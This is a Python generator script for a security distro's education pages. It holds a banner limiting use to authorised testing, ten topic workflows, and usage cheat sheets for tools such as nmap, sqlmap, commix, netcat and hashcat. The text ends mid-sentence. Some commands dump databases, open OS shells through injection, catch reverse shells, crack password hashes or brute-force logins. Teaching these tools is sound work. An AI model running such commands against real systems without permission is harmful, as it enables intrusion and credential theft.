#!/usr/bin/env python3
"""Generate monodot's security-education content from one source of truth.

Emits, into <out>/:
  guides/<topic>.md   one guide per topic: what it is, the workflow, the tools (names + one line).
                      NO per-tool how-to here (that lives in tools/).
  tools/<tool>.md     one file per tool: how to use THAT tool, with example commands.
  packages.txt        the pacman package list the ISO installs.
  index.json          topic/tool index the `monodot-sec` program reads.

Run:  python3 gen_sec.py <out_dir>
Guard: every tool named in a topic must have a TOOLS entry, and vice versa.
"""
import json
import os
import sys

BANNER = """\
================================================================================
  monodot security tools  —  AUTHORISED TESTING ONLY
--------------------------------------------------------------------------------
  These tools are for learning, for your own systems, for lab targets you own,
  and for engagements you have WRITTEN permission to test. Scanning, accessing
  or attacking systems you do not own or lack permission to test is illegal in
  most countries (e.g. the US CFAA, the UK Computer Misuse Act) and can end in
  prosecution. You are responsible for what you run. When in doubt, stop.

  Safe places to practise: your own VMs, scanme.nmap.org (Nmap's public target),
  HackTheBox, TryHackMe, PortSwigger Web Security Academy, OWASP Juice Shop,
  VulnHub, picoCTF, and the DVWA / Metasploitable VMs.
================================================================================"""

# ---------------------------------------------------------------- topics (ordered)
# slug -> (title, intro paragraph, workflow lines, [tool names in order])
TOPICS = {
    "recon": (
        "Reconnaissance & enumeration",
        "Recon is finding out what a target exposes before you touch it in anger: which "
        "hosts, ports, services, versions, subdomains, shares and users exist. It is the "
        "largest and most valuable phase — most of a real engagement is careful enumeration, "
        "not exploitation. Passive recon reads public data (DNS, WHOIS, certificates) without "
        "sending traffic to the target; active recon probes the target directly.",
        ["Scope first — know exactly what you are allowed to touch.",
         "Passive: map names and infrastructure (whois, dig, subfinder, amass).",
         "Active: find live hosts and open ports (nmap, masscan, rustscan).",
         "Enumerate each service deeply (whatweb, smbclient, enum4linux-ng, nbtscan).",
         "Write everything down — recon output drives every later phase."],
        ["nmap", "rustscan", "masscan", "amass", "subfinder", "dnsrecon", "dnsenum",
         "whois", "dig", "whatweb", "wafw00f", "enum4linux-ng", "nbtscan", "smbclient", "netcat"],
    ),
    "web": (
        "Web application testing",
        "Web apps are the most common attack surface. Testing them means mapping the app, "
        "finding hidden content and parameters, and probing inputs for flaws from the OWASP "
        "Top 10: injection (SQL, command), cross-site scripting, broken access control, "
        "misconfiguration. An intercepting proxy sits between your browser and the app so you "
        "can read and change every request.",
        ["Map the app and its tech (whatweb, nuclei, a proxy like ZAP).",
         "Discover hidden paths and files (gobuster, ffuf, feroxbuster).",
         "Find parameters, then test each input (arjun, sqlmap, xsstrike, commix).",
         "For known stacks use a targeted scanner (wpscan for WordPress).",
         "Confirm findings by hand in the proxy — scanners produce false positives."],
        ["zaproxy", "sqlmap", "nikto", "nuclei", "gobuster", "ffuf", "feroxbuster",
         "wpscan", "whatweb", "commix", "xsstrike", "arjun"],
    ),
    "passwords": (
        "Password & credential attacks",
        "Password attacks come in two shapes. Online attacks try logins against a live "
        "service (slow, noisy, lockout-prone). Offline attacks crack captured hashes on your "
        "own hardware (fast, silent) — this is where GPUs and good wordlists matter. Good "
        "wordlists and targeted rules beat raw brute force almost every time.",
        ["Identify the hash type before cracking (hashid).",
         "Build a target-specific wordlist (cewl from the site, crunch for patterns, seclists).",
         "Offline crack captured hashes (hashcat on GPU, john on CPU).",
         "Online, only where allowed and lockout-aware (hydra, medusa, ncrack).",
         "Report cracked passwords as a password-policy finding, never a trophy."],
        ["hashcat", "john", "hashid", "hydra", "medusa", "ncrack", "cewl", "crunch", "seclists"],
    ),
    "wireless": (
        "Wi-Fi & wireless security",
        "Wireless testing checks whether nearby networks leak access: weak WPA2 passphrases, "
        "WPS PINs, or clients that can be de-authenticated. It needs a wireless adapter that "
        "supports monitor mode and packet injection. You may only test networks you own or "
        "have explicit permission to test — capturing others' traffic is wiretapping.",
        ["Put the adapter in monitor mode and (optionally) randomise its MAC (macchanger).",
         "Survey and capture handshakes (airodump-ng from aircrack-ng, wifite to automate).",
         "Capture PMKID without a client (hcxtools).",
         "Crack the captured handshake offline (aircrack-ng, or feed hashcat).",
         "Test WPS only where allowed (reaver)."],
        ["aircrack-ng", "wifite", "reaver", "hcxtools", "bettercap", "macchanger"],
    ),
    "network": (
        "Network attacks, MITM & sniffing",
        "On a local network an attacker can watch traffic, answer name-resolution requests to "
        "impersonate hosts, and sit between two machines (man-in-the-middle). These techniques "
        "reveal cleartext credentials and let you tamper with traffic. They are powerful and "
        "disruptive — only run them on networks you are authorised to test.",
        ["Watch first, passively (wireshark, tcpdump, termshark).",
         "Poison name resolution to capture hashes (responder).",
         "Put yourself between hosts (bettercap, ettercap).",
         "Reach internal services through a foothold (socat, proxychains).",
         "Replay or craft packets to probe behaviour (tcpreplay, hping)."],
        ["wireshark", "tcpdump", "termshark", "responder", "bettercap", "ettercap",
         "socat", "proxychains", "tcpreplay", "hping"],
    ),
    "exploitation": (
        "Exploitation & post-exploitation",
        "Exploitation turns a found weakness into access; post-exploitation is what you do with "
        "that access (loot, move laterally, escalate). Frameworks package exploits, payloads and "
        "sessions so you can work repeatably. On a real engagement, exploitation is a small, "
        "careful step taken only within scope — a crashed production box is a bad day.",
        ["Search for a matching exploit (searchsploit, Metasploit search).",
         "Understand the exploit before running it — read the code.",
         "Use a framework to deliver it and manage sessions (metasploit).",
         "For Windows/AD, use protocol tools (impacket, netexec).",
         "Social-engineering payloads only with explicit written scope (set)."],
        ["metasploit", "searchsploit", "impacket", "netexec", "set"],
    ),
    "reversing": (
        "Reverse engineering & binary analysis",
        "Reverse engineering is understanding what a compiled program does without its source: "
        "static analysis reads the disassembly, dynamic analysis runs it under a debugger. It is "
        "core to malware analysis, CTF binary challenges, and finding memory-safety bugs. Analyse "
        "untrusted binaries in a disposable VM with no network.",
        ["Triage the file and its protections (binwalk, checksec).",
         "Read it statically (ghidra for decompilation, radare2 for fast CLI work).",
         "Run it under control (gdb, ideally with a plugin like pwndbg).",
         "Find ROP gadgets for exploitation challenges (ropper).",
         "Iterate between static and dynamic views until the logic is clear."],
        ["ghidra", "radare2", "gdb", "ropper", "checksec", "binwalk"],
    ),
    "forensics": (
        "Digital forensics & incident response",
        "Forensics recovers and analyses evidence from disks, memory and files — after an "
        "incident, or to answer 'what happened'. The golden rule is to work on copies and never "
        "alter the original. Memory forensics catches what disk forensics misses: running "
        "processes, injected code, network connections and keys.",
        ["Preserve the original; work on an image (hash it first).",
         "Carve deleted files from images (foremost, scalpel, sleuthkit).",
         "Analyse a memory capture (volatility3).",
         "Read file metadata and hidden structure (exiftool, binwalk).",
         "Hunt for known-bad patterns across files (yara)."],
        ["sleuthkit", "volatility3", "foremost", "scalpel", "exiftool", "yara", "binwalk"],
    ),
    "stego": (
        "Steganography & data hiding",
        "Steganography hides data inside other files — a message in an image's pixels, a zip "
        "glued onto a PNG. It shows up constantly in CTFs and occasionally in real malware and "
        "exfiltration. The workflow is to inspect a file every way you can until the hidden "
        "payload reveals itself.",
        ["Inspect metadata and look for appended data (exiftool, binwalk).",
         "Carve out anything embedded (foremost, binwalk -e).",
         "For PNG/BMP, test the bit planes (zsteg, stegsolve).",
         "For JPEG with a password, crack/extract (stegseek, outguess).",
         "Think about the challenge's theme — it hints at the method."],
        ["binwalk", "exiftool", "zsteg", "stegseek", "outguess", "stegsolve", "foremost"],
    ),
    "defense": (
        "Hardening & blue team",
        "Offence informs defence. The same knowledge lets you harden a system: audit its "
        "configuration, scan for malware and rootkits, and write detection rules. Every monodot "
        "install can be audited with these — run them on your own machine to see what an attacker "
        "would find, then fix it.",
        ["Audit the system against hardening benchmarks (lynis).",
         "Check for rootkits and tampering (chkrootkit).",
         "Scan files for malware (clamav).",
         "Write and run detection signatures (yara).",
         "Verify your own exposure from the outside (nmap against yourself)."],
        ["lynis", "chkrootkit", "clamav", "yara", "nmap"],
    ),
}

TOOLS = {}

# ============================ RECON ============================
TOOLS["nmap"] = dict(pkg="nmap", title="Nmap — network & port scanner", oneliner="The standard tool for discovering hosts, ports, services and versions.", body="""\
Nmap finds live hosts and open ports, identifies services and versions, and runs
scripts (NSE) for deeper checks. It is the first active-recon tool you reach for.

  nmap -sn 10.0.0.0/24                 # ping sweep: which hosts are up (no port scan)
  nmap -p- 10.0.0.5                    # scan all 65535 TCP ports
  nmap -sV -sC -p 22,80,443 10.0.0.5   # versions + default scripts on named ports
  nmap -sV -O 10.0.0.5                 # service versions + OS guess (needs root)
  nmap -sU --top-ports 50 10.0.0.5     # top 50 UDP ports (slow)
  nmap -A -T4 10.0.0.5                 # aggressive: versions, OS, scripts, traceroute
  nmap --script vuln 10.0.0.5          # run the 'vuln' category of NSE scripts
  nmap -oA scan 10.0.0.5               # save output in all formats (scan.nmap/.gnmap/.xml)

Flags: -sS SYN scan (default as root), -sT connect scan, -Pn skip host discovery,
-T0..T5 timing (T4 fast, T1 stealthy), --open show only open ports.
Practice target: nmap -sV scanme.nmap.org  (public, you are allowed to scan it).
Docs: man nmap · https://nmap.org/book/""")

TOOLS["rustscan"] = dict(pkg="rustscan", title="RustScan — fast port pre-scanner", oneliner="Scans all ports in seconds, then hands the open ones to Nmap.", body="""\
RustScan sweeps every port very fast, then pipes the open ones into Nmap for the
slow, detailed work. Use it to turn a full-port scan from minutes into seconds.

  rustscan -a 10.0.0.5                       # scan all ports, auto-run nmap -A on open ones
  rustscan -a 10.0.0.5 -r 1-1000             # only ports 1-1000
  rustscan -a 10.0.0.5 -- -sV -sC            # pass flags after -- straight to nmap
  rustscan -a 10.0.0.0/24 -g                 # 'greppable' one-line-per-host output
  rustscan -a 10.0.0.5 -b 2000               # batch size (lower it on flaky networks)

-b controls how many ports are probed at once; too high on a bad link gives false
negatives. Everything after -- is standard Nmap, so all your Nmap flags still work.
Docs: rustscan --help · https://rustscan.github.io/RustScan/""")

TOOLS["masscan"] = dict(pkg="masscan", title="Masscan — internet-scale port scanner", oneliner="Scans huge IP ranges extremely fast; use low rates on networks you share.", body="""\
Masscan is the fastest port scanner, built for scanning large ranges. It only finds
open ports (no service detection) — follow up with Nmap. Its speed can overwhelm
networks and trip IDS, so keep --rate sane unless you own the whole path.

  masscan 10.0.0.0/16 -p80,443 --rate 1000       # scan a /16 for two ports at 1000 pkt/s
  masscan 10.0.0.5 -p0-65535 --rate 500          # all ports on one host
  masscan 10.0.0.0/24 --top-ports 100            # the 100 most common ports
  masscan -p80 10.0.0.0/24 -oL out.txt           # list output for later parsing
  masscan --rate 100 ...                          # be polite / stealthy on shared links

Needs root (raw sockets). --rate is packets/second across the WHOLE scan — start low.
Masscan has its own TCP stack; exclude your own addresses with --excludefile.
Docs: man masscan · https://github.com/robertdavidgraham/masscan""")

TOOLS["amass"] = dict(pkg="amass", title="Amass — subdomain enumeration & mapping", oneliner="Maps an organisation's external attack surface from DNS and OSINT.", body="""\
Amass discovers subdomains and maps the external footprint of a domain using many
passive OSINT sources, plus optional active resolution. Great for widening scope
inside an authorised engagement.

  amass enum -passive -d example.com             # passive only: no traffic to the target
  amass enum -active -d example.com -o subs.txt  # active resolution, save results
  amass enum -brute -d example.com               # brute-force subdomains with a wordlist
  amass intel -d example.com -whois              # find related domains via WHOIS
  amass db -d example.com -show                  # show results stored from earlier runs

Passive mode is safe recon (queries third parties, not the target). Active mode
resolves names against the target's DNS. Add API keys in the config for more sources.
Docs: amass enum -h · https://github.com/owasp-amass/amass""")

TOOLS["subfinder"] = dict(pkg="subfinder", title="subfinder — passive subdomain finder", oneliner="Fast, passive subdomain discovery from public sources.", body="""\
subfinder finds subdomains purely from passive sources (certificate logs, DNS
aggregators), so it sends nothing to the target. It is the quick first step before
resolving and scanning what it finds.

  subfinder -d example.com                       # list discovered subdomains
  subfinder -d example.com -o subs.txt           # save to a file
  subfinder -dL domains.txt -o all.txt           # many root domains from a file
  subfinder -d example.com -all                  # use every source (slower, more results)
  subfinder -d example.com -silent | httpx       # pipe into a live-host checker

Pair it with a resolver/prober to find which subdomains are actually live, then scan
only those. Add API keys in ~/.config/subfinder for more coverage.
Docs: subfinder -h · https://github.com/projectdiscovery/subfinder""")

TOOLS["dnsrecon"] = dict(pkg="dnsrecon", title="dnsrecon — DNS enumeration", oneliner="Pulls records, attempts zone transfers and brute-forces names.", body="""\
dnsrecon enumerates DNS: standard records, zone transfers (a classic misconfig that
dumps every record), and subdomain brute force. DNS often reveals internal hostnames
and infrastructure.

  dnsrecon -d example.com                        # standard records (A, MX, NS, SOA, TXT)
  dnsrecon -d example.com -t axfr                # try a zone transfer on each nameserver
  dnsrecon -d example.com -D wordlist.txt -t brt # brute-force subdomains from a wordlist
  dnsrecon -r 10.0.0.0/24                         # reverse-lookup a range (PTR records)
  dnsrecon -d example.com -t std -j out.json      # JSON output

A successful AXFR (zone transfer) is itself a finding — report it. Use a subdomain
wordlist from seclists for -t brt.
Docs: dnsrecon -h · https://github.com/darkoperator/dnsrecon""")

TOOLS["dnsenum"] = dict(pkg="dnsenum", title="dnsenum — DNS info gathering", oneliner="All-in-one DNS record dump, zone-transfer test and subdomain brute force.", body="""\
dnsenum gathers DNS information in one run: records, nameservers, MX, zone-transfer
attempts, Google scraping and subdomain brute force. Overlaps dnsrecon; either is fine.

  dnsenum example.com                            # full default enumeration
  dnsenum --enum example.com                     # shortcut for common thorough options
  dnsenum -f wordlist.txt example.com            # brute-force subdomains from a file
  dnsenum --dnsserver 8.8.8.8 example.com        # use a specific resolver
  dnsenum -o out.xml example.com                 # save XML output

The zone-transfer attempt runs automatically — watch for a server that allows it.
Docs: dnsenum -h · https://github.com/fwaeytens/dnsenum""")

TOOLS["whois"] = dict(pkg="whois", title="whois — domain & IP registration lookup", oneliner="Who owns a domain or IP block, and their contact/registrar data.", body="""\
whois queries registration databases for a domain or IP: owner, registrar, name
servers, dates, and the netblock an IP belongs to. Pure passive recon.

  whois example.com                              # domain registration details
  whois 8.8.8.8                                  # which org owns this IP / netblock
  whois -h whois.arin.net 8.8.8.8                # query a specific WHOIS server
  whois AS15169                                  # look up an autonomous system number

Use it to confirm an IP is actually in your target's range before scanning, and to
find the netblocks and related domains in scope.
Docs: man whois""")

TOOLS["dig"] = dict(pkg="bind", title="dig — DNS lookup", oneliner="The precise way to query any DNS record type.", body="""\
dig is the surgical DNS query tool: ask any record type, any server, and read the
raw answer. Essential for verifying what subfinder/amass report.

  dig example.com A                              # IPv4 address record
  dig example.com MX +short                      # mail servers, terse output
  dig example.com ANY                            # all record types (often filtered now)
  dig @8.8.8.8 example.com                        # ask a specific resolver
  dig axfr @ns1.example.com example.com          # attempt a zone transfer
  dig -x 8.8.8.8                                  # reverse lookup (PTR) for an IP

+short trims to just the answer. A working axfr dumps the whole zone — a finding.
The `bind` package also gives you `host` and `nslookup`.
Docs: man dig""")

TOOLS["whatweb"] = dict(pkg="whatweb", title="WhatWeb — web technology fingerprinter", oneliner="Identifies a website's server, CMS, frameworks and plugins.", body="""\
WhatWeb fingerprints what a website runs — server, CMS, JS libraries, analytics,
versions — from a single request. Knowing the stack tells you which later tools to use
(e.g. WordPress -> wpscan).

  whatweb example.com                            # one-line summary of the tech stack
  whatweb -v example.com                         # verbose: every plugin that matched
  whatweb -a 3 example.com                       # aggression 3 = more probes, more detail
  whatweb -i urls.txt                            # scan many URLs from a file
  whatweb --log-json out.json example.com        # machine-readable output

Aggression 1 is a single stealthy request; 3-4 send more probes. Run it early so the
result steers the rest of your web testing.
Docs: whatweb -h · https://github.com/urbanadventurer/WhatWeb""")

TOOLS["wafw00f"] = dict(pkg="wafw00f", title="wafw00f — web firewall detector", oneliner="Detects whether a web app firewall sits in front of a site.", body="""\
wafw00f tells you if a WAF (Cloudflare, AWS WAF, ModSecurity, ...) is protecting a
site, and often which one. Knowing the WAF explains blocked requests and shapes how
you tune later scans.

  wafw00f example.com                            # detect and name the WAF, if any
  wafw00f -a example.com                         # test against ALL known WAF signatures
  wafw00f -i urls.txt                            # check many sites from a file
  wafw00f -l                                     # list every WAF it can recognise

If a WAF is present, slow your scanners down and expect filtering; a 403 on benign
paths usually means the WAF, not the app.
Docs: wafw00f -h · https://github.com/EnableSecurity/wafw00f""")

TOOLS["enum4linux-ng"] = dict(pkg="enum4linux-ng", title="enum4linux-ng — SMB/Windows enumeration", oneliner="Pulls users, shares, groups and policy from Windows/Samba over SMB.", body="""\
enum4linux-ng enumerates Windows and Samba hosts over SMB: shares, users, groups,
password policy and OS info — often without credentials. A rewrite of the classic
enum4linux. Point it at port 445.

  enum4linux-ng 10.0.0.5                         # full default enumeration
  enum4linux-ng -A 10.0.0.5                       # all simple enumeration, verbose
  enum4linux-ng -u user -p pass 10.0.0.5          # authenticated (far more data)
  enum4linux-ng -U 10.0.0.5                        # users only
  enum4linux-ng -S 10.0.0.5                        # shares only
  enum4linux-ng -oJ out 10.0.0.5                   # JSON/YAML output to out.json/.yaml

Null-session enumeration (no creds) still works on many hosts — a finding in itself.
Feed discovered usernames into password attacks.
Docs: enum4linux-ng -h · https://github.com/cddmp/enum4linux-ng""")

TOOLS["nbtscan"] = dict(pkg="nbtscan", title="nbtscan — NetBIOS name scanner", oneliner="Sweeps a subnet for NetBIOS names, workgroups and MACs.", body="""\
nbtscan quickly sweeps a network for NetBIOS over TCP/IP, returning each host's
NetBIOS name, workgroup/domain, logged-in user and MAC. Fast way to map Windows hosts.

  nbtscan 10.0.0.0/24                            # scan a subnet
  nbtscan -v 10.0.0.5                            # verbose, all name-table entries
  nbtscan -r 10.0.0.0/24                         # use source port 137 (bypasses some filters)
  nbtscan -f hosts.txt                           # targets from a file

Useful on internal engagements to spot domain controllers and naming conventions
before deeper SMB enumeration.
Docs: man nbtscan""")

TOOLS["smbclient"] = dict(pkg="smbclient", title="smbclient — SMB/CIFS share client", oneliner="Lists and browses Windows/Samba file shares, like an FTP client.", body="""\
smbclient connects to SMB file shares to list them and read/write files. Open or
guest-readable shares frequently leak credentials, configs and sensitive data.

  smbclient -L //10.0.0.5 -N                     # list shares, no password (null session)
  smbclient -L //10.0.0.5 -U user                # list shares as a user (prompts for pass)
  smbclient //10.0.0.5/share -N                  # open a share; then use ls, get, put, cd
  smbclient //10.0.0.5/share -U 'DOM\\user%pass' # connect with domain creds inline
  smbclient //10.0.0.5/share -c 'recurse; ls'    # run commands non-interactively

Inside the prompt: `get file` downloads, `mget *` downloads many, `prompt off` avoids
per-file confirmation. A readable share with sensitive files is a reportable finding.
Docs: man smbclient""")

TOOLS["netcat"] = dict(pkg="openbsd-netcat", title="netcat (nc) — TCP/UDP swiss army knife", oneliner="Reads/writes raw network connections: banners, transfers, shells.", body="""\
netcat opens raw TCP/UDP connections. It grabs banners, transfers files, and catches
reverse shells. The `nc` binary here is the OpenBSD build. Indispensable glue.

  nc -nv 10.0.0.5 80                             # connect to a port, read its banner
  printf 'HEAD / HTTP/1.0\\r\\n\\r\\n' | nc 10.0.0.5 80   # send a raw HTTP request
  nc -lvnp 4444                                  # listen on 4444 (catch a reverse shell)
  nc -nv 10.0.0.5 20-25                          # sweep a small port range
  nc -w3 10.0.0.5 4444 < file                    # send a file to a listener
  nc -lvnp 4444 > out                            # receive a file

The classic shell catcher: start `nc -lvnp 4444`, then have the target connect back.
On most listeners use rlwrap/stty for a usable shell. UDP: add -u.
Docs: man nc""")

# ============================ WEB ============================
TOOLS["zaproxy"] = dict(pkg="zaproxy", title="OWASP ZAP — intercepting web proxy & scanner", oneliner="Sits between browser and app so you can read, edit and replay requests.", body="""\
ZAP is an intercepting proxy and web scanner (an open-source Burp Suite). You route
your browser through it to see every request/response, change them on the fly, replay
them, and run active/passive scans.

  zaproxy                                        # launch the GUI
  # Then: set your browser proxy to 127.0.0.1:8080 and import ZAP's CA cert for HTTPS.
  zap.sh -cmd -quickurl http://10.0.0.5 -quickout report.html   # headless quick scan
  zap.sh -daemon -port 8090 -config api.key=KEY  # run as an API/automation daemon

Core workflow: browse the app through ZAP (it builds a site tree), turn on Intercept
to pause and edit a request, use the Manual Request Editor to replay, then run an
Active Scan on in-scope nodes only. Always set the Scope so you never scan out of bounds.
Docs: Help menu · https://www.zaproxy.org/docs/""")

TOOLS["sqlmap"] = dict(pkg="sqlmap", title="sqlmap — automatic SQL injection", oneliner="Detects and exploits SQL injection, then dumps the database.", body="""\
sqlmap automates finding and exploiting SQL injection. Given a request, it confirms
the flaw, fingerprints the DB, and can enumerate and dump data — or get a shell.
Powerful and noisy: only against targets you are authorised to test.

  sqlmap -u 'http://10.0.0.5/item?id=1'          # test the id parameter
  sqlmap -u 'http://10.0.0.5/item?id=1' --dbs    # list databases if injectable
  sqlmap -u '...' -D shop --tables               # tables in database 'shop'
  sqlmap -u '...' -D shop -T users --dump        # dump the users table
  sqlmap -r request.txt                          # use a full request saved from a proxy
  sqlmap -r request.txt --batch --level 3 --risk 2  # non-interactive, deeper tests
  sqlmap -u '...' --os-shell                      # try for an OS shell (high impact)

Save a request from ZAP/Burp to a file and feed it with -r for POST/auth/headers.
--level and --risk raise thoroughness and intrusiveness; keep them modest in prod.
Docs: sqlmap -hh · https://github.com/sqlmapproject/sqlmap/wiki""")

TOOLS["nikto"] = dict(pkg="nikto", title="Nikto — web server scanner", oneliner="Checks a web server for known bad files, misconfigs and headers.", body="""\
Nikto scans a web server for thousands of known-dangerous files, outdated versions,
and configuration problems. It is loud and fast — a quick first look, not a stealthy
one. Expect false positives; confirm by hand.

  nikto -h http://10.0.0.5                       # scan a host
  nikto -h 10.0.0.5 -p 80,443,8080               # multiple ports
  nikto -h http://10.0.0.5 -ssl                  # force HTTPS
  nikto -h http://10.0.0.5 -Tuning 9             # only SQLi-related checks (see -Tuning help)
  nikto -h http://10.0.0.5 -o report.html -Format htm   # HTML report

-Tuning selects check categories. Nikto announces itself clearly in logs, so use it
where that is acceptable. Pair with a proxy to verify anything interesting.
Docs: nikto -Help · https://github.com/sullo/nikto""")

TOOLS["nuclei"] = dict(pkg="nuclei", title="nuclei — template-based vulnerability scanner", oneliner="Fast scanner driven by a huge community library of YAML checks.", body="""\
nuclei runs thousands of community-written templates (CVEs, misconfigs, exposures,
default creds) against one or many targets. Low false-positive, very fast, and easy
to scope to specific checks. Modern replacement for a lot of ad-hoc scanning.

  nuclei -update-templates                       # fetch/refresh the template library (first run)
  nuclei -u http://10.0.0.5                      # run all templates against one target
  nuclei -list urls.txt                          # scan many targets from a file
  nuclei -u http://10.0.0.5 -tags cve,exposure   # only CVE and exposure templates
  nuclei -u http://10.0.0.5 -severity high,critical   # only high/critical findings
  nuclei -u http://10.0.0.5 -t http/technologies/     # a specific template path

Scope with -tags/-severity so you only run what is in scope. Pipe subfinder/httpx
output straight into -list. You can write your own YAML templates too.
Docs: nuclei -h · https://docs.projectdiscovery.io/tools/nuclei""")

TOOLS["gobuster"] = dict(pkg="gobuster", title="gobuster — content & DNS brute forcer", oneliner="Finds hidden web paths, files, vhosts and subdomains by wordlist.", body="""\
gobuster brute-forces hidden content: directories and files on a web server, DNS
subdomains, or virtual hosts. Hidden admin panels and backup files are classic finds.

  gobuster dir -u http://10.0.0.5 -w /usr/share/seclists/Discovery/Web-Content/common.txt
  gobuster dir -u http://10.0.0.5 -w LIST -x php,txt,bak   # also try these extensions
  gobuster dir -u http://10.0.0.5 -w LIST -s 200,204,301,302,307   # only these codes
  gobuster dns -d example.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
  gobuster vhost -u http://10.0.0.5 -w LIST      # discover virtual hosts
  gobuster dir -u http://10.0.0.5 -w LIST -t 50  # 50 threads (faster)

Wordlists live under /usr/share/seclists after you install seclists. Add -k to ignore
TLS cert errors. -x extensions and -t threads are the knobs you will tune most.
Docs: gobuster dir --help · https://github.com/OJ/gobuster""")

TOOLS["ffuf"] = dict(pkg="ffuf", title="ffuf — fast web fuzzer", oneliner="Fuzzes any part of a request (path, params, headers) at high speed.", body="""\
ffuf ('fuzz faster u fool') puts the FUZZ keyword anywhere in a request and tries
every wordlist entry there — paths, parameters, values, headers, vhosts. More flexible
than a pure directory buster.

  ffuf -u http://10.0.0.5/FUZZ -w LIST           # directory/file discovery
  ffuf -u http://10.0.0.5/FUZZ -w LIST -e .php,.bak   # with extensions
  ffuf -u 'http://10.0.0.5/item?FUZZ=1' -w params.txt # find valid parameter NAMES
  ffuf -u 'http://10.0.0.5/item?id=FUZZ' -w vals.txt  # fuzz a parameter VALUE
  ffuf -u http://10.0.0.5 -H 'Host: FUZZ.example.com' -w subs.txt  # vhost fuzzing
  ffuf -u http://10.0.0.5/FUZZ -w LIST -fc 404   # filter OUT 404s
  ffuf -u http://10.0.0.5/FUZZ -w LIST -mc 200,301 -fs 1234  # match codes, filter size

Noise control is the skill: -mc match codes, -fc filter codes, -fs/-fw filter by
response size/words to hide uniform 'not found' pages. -t sets threads.
Docs: ffuf -h · https://github.com/ffuf/ffuf""")

TOOLS["feroxbuster"] = dict(pkg="feroxbuster", title="feroxbuster — recursive content discovery", oneliner="Directory brute forcer that automatically recurses into what it finds.", body="""\
feroxbuster brute-forces web content like gobuster but recurses automatically: when it
finds a directory, it dives into it. Fast (Rust) and good at mapping deep trees.

  feroxbuster -u http://10.0.0.5                 # uses a built-in wordlist, recurses
  feroxbuster -u http://10.0.0.5 -w LIST         # your wordlist
  feroxbuster -u http://10.0.0.5 -x php,bak,txt  # extensions to append
  feroxbuster -u http://10.0.0.5 -d 2            # limit recursion depth to 2
  feroxbuster -u http://10.0.0.5 -C 404,403      # filter out these status codes
  feroxbuster -u http://10.0.0.5 -r              # follow redirects

-d caps recursion depth so a deep site does not explode. Press ENTER during a run for
a live menu to cancel specific scans. -k ignores TLS errors.
Docs: feroxbuster -h · https://github.com/epi052/feroxbuster""")

TOOLS["wpscan"] = dict(pkg="wpscan", title="WPScan — WordPress security scanner", oneliner="Enumerates WordPress users, themes and vulnerable plugins.", body="""\
WPScan is the dedicated WordPress scanner: it finds the core version, enumerates
users, and lists installed themes/plugins with known vulnerabilities. If WhatWeb says
WordPress, this is your next step.

  wpscan --url http://10.0.0.5                   # basic scan
  wpscan --url http://10.0.0.5 -e u              # enumerate usernames
  wpscan --url http://10.0.0.5 -e vp,vt          # vulnerable plugins and themes
  wpscan --url http://10.0.0.5 -e ap             # ALL plugins (slower, more thorough)
  wpscan --url http://10.0.0.5 -U users.txt -P passwords.txt   # brute-force logins
  wpscan --url http://10.0.0.5 --api-token TOKEN # include CVE data (free token from wpscan.com)

Vulnerability data needs a free API token; without it you still get enumeration.
Found usernames + a wordlist feed the --password brute force (watch for lockouts).
Docs: wpscan -h · https://github.com/wpscanteam/wpscan""")

TOOLS["commix"] = dict(pkg="commix", title="commix — command injection exploiter", oneliner="Automates finding and exploiting OS command injection.", body="""\
commix (COMMand Injection eXploiter) automates detecting and exploiting OS command
injection — where user input reaches a shell. On success it gives you command
execution or a shell on the target.

  commix -u 'http://10.0.0.5/ping?host=127.0.0.1'   # test the host parameter
  commix -u '...' --data='host=127.0.0.1'           # test a POST body field
  commix -r request.txt                              # use a saved request (headers/auth)
  commix -u '...' --os-cmd='id'                      # run a single command on success
  commix -u '...' --os-shell                         # drop into an interactive shell

Mark the suspected injection point, or let commix test each parameter. Confirm the
underlying bug by hand before reporting — automated exploitation can be destructive.
Docs: commix -h · https://github.com/commixproject/commix""")

TOOLS["xsstrike"] = dict(pkg="xsstrike", title="XSStrike — XSS detection suite", oneliner="Smart cross-site-scripting fuzzer with context analysis.", body="""\
XSStrike tests for cross-site scripting more intelligently than a blind fuzzer: it
analyses where your input lands (HTML, attribute, script) and crafts payloads for that
context, with WAF detection and crawling.

  xsstrike -u 'http://10.0.0.5/search?q=test'    # test the q parameter
  xsstrike -u '...' --data 'q=test'              # test a POST parameter
  xsstrike -u 'http://10.0.0.5' --crawl          # crawl the site and test what it finds
  xsstrike -u '...' --fuzzer                      # fuzz to see which characters survive
  xsstrike -u '...' --blind                       # test for blind XSS (needs a collector)

Reflected XSS is confirmed when your payload executes in the response; verify in a real
browser. Keep payloads harmless (e.g. a benign alert) and never target live users.
Docs: xsstrike --help · https://github.com/s0md3v/XSStrike""")

TOOLS["arjun"] = dict(pkg="arjun", title="Arjun — HTTP parameter discovery", oneliner="Finds hidden GET/POST parameters an endpoint secretly accepts.", body="""\
Arjun discovers hidden parameters a web endpoint accepts but does not advertise.
Undocumented parameters often reach sensitive code paths (debug flags, injection
points), so finding them widens what you can test.

  arjun -u http://10.0.0.5/api                   # find GET parameters
  arjun -u http://10.0.0.5/api -m POST           # test POST parameters
  arjun -u http://10.0.0.5/api -m JSON           # JSON body parameters
  arjun -u http://10.0.0.5/api -w params.txt     # custom parameter wordlist
  arjun -i urls.txt -oT out.txt                  # many endpoints from a file

It infers a parameter is real by watching how the response changes. Feed discovered
parameters into sqlmap/ffuf/xsstrike for the actual vulnerability testing.
Docs: arjun -h · https://github.com/s0md3v/Arjun""")

# ============================ PASSWORDS ============================
TOOLS["hashcat"] = dict(pkg="hashcat", title="hashcat — GPU password cracker", oneliner="The fastest offline hash cracker; uses your GPU and smart rules.", body="""\
hashcat cracks password hashes offline using the GPU. You give it hashes and a strategy
(wordlist, rules, mask) and it recovers the plaintext. The go-to for captured hashes.

  hashcat -m 0 -a 0 hashes.txt rockyou.txt       # MD5 (-m 0), dictionary attack (-a 0)
  hashcat -m 1000 -a 0 hashes.txt rockyou.txt    # NTLM hashes
  hashcat -m 1800 -a 0 hashes.txt rockyou.txt    # sha512crypt (Linux /etc/shadow)
  hashcat -m 0 -a 0 hashes.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule  # +rules
  hashcat -m 0 -a 3 hashes.txt '?u?l?l?l?l?d?d'  # mask/brute: Upper+4 lower+2 digits
  hashcat -m 0 hashes.txt rockyou.txt --show     # show already-cracked results
  hashcat --example-hashes | less                # find the -m number for your hash format

-m is the hash type (use hashid or --example-hashes to find it). -a is the attack
